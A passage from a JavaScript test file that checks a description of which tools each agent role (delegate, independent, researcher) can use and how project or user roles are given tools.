    assert.match(d, /delegate and general-purpose: read, grep, find, ls, code_search, write, edit, bash, the research tools and mina_codemode/);
    assert.match(d, /independent: read, grep, find and ls/);
    assert.match(d, /researcher: read, grep, find, ls, the research tools and mina_codemode/);
    assert.match(d, /A project or user role gets a tool by listing it in its tools: line/);
  } finally { await f.shutdown(); }
});
